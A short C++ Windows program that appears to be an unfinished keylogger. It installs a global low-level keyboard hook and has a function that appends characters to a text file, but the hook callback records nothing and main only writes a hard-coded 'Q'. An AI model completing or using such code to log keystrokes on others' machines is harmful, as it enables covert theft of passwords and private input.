#include <iostream>
#include <fstream>

#include <Windows.h>

#include <vector>
#include <string>

#if 1
    #define DEBUG
#endif

using namespace std;


void saveKeys(UCHAR OutChar){

  // Create and open a text file
  fstream MyFile("filename.txt", fstream::in | fstream::out | fstream::app);

  // Write to the file
  MyFile << OutChar;
  
  // Close the file
  MyFile.close();

}



LRESULT CALLBACK LoggerKeyboardProc(
   int    nCode,
   WPARAM wParam,
   LPARAM lParam
){


return CallNextHookEx(NULL,nCode,wParam, lParam);
}


int main() {

    HHOOK KbdHook = SetWindowsHookExW( WH_KEYBOARD_LL,  LoggerKeyboardProc, NULL, 0);
    if (KbdHook == NULL )
    {
        #ifdef DEBUG
            std::cout << "Fail NULL" << std::endl;
        #endif
        return -1;

    } else {
        #ifdef DEBUG
            std::cout << "Success over 1" << std::endl;
        #endif
    }
    
    saveKeys('Q');
    return 0;
} 
 